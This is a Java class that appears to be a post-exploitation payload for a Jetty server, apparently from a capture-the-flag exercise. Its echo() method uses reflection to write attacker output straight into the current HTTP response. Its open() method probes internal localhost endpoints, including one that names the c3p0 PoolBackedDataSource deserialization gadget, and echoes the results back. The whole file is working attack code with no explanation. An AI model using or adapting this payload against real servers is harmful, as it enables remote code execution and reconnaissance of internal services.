import java.net.*;
import java.net.http.*;

public class ProbeLobby {
  static void echo(String s) throws Exception {
    Object c = Class.forName("org.eclipse.jetty.server.HttpConnection").getMethod("getCurrentConnection").invoke(null);
    Object r = c.getClass().getMethod("getHttpChannel").invoke(c);
    r = r.getClass().getMethod("getResponse").invoke(r);
    Object out = r.getClass().getMethod("getOutputStream").invoke(r);
    out.getClass().getMethod("write", byte[].class).invoke(out, (Object)s.getBytes());
    out.getClass().getMethod("flush").invoke(out);
  }
  static String get(String path) throws Exception {
    HttpRequest req = HttpRequest.newBuilder(URI.create("http://127.0.0.1:8080" + path)).build();
    return HttpClient.newHttpClient().send(req, HttpResponse.BodyHandlers.ofString()).body();
  }
  public static void open() throws Exception {
    StringBuilder sb = new StringBuilder();
    try {
      sb.append("[root] ").append(get("/")).append("\n");
      sb.append("[door] ").append(get("/door")).append("\n");
      sb.append("[offer-random] ").append(get("/offer?book=random&text=c3p0%23PoolBackedDataSource")).append("\n");
      sb.append("[door2] ").append(get("/door")).append("\n");
    } catch (Throwable t) {
      sb.append("EX: ").append(t.getClass().getName()).append(" :: ").append(t.getMessage());
    }
    echo(sb.toString());
  }
}
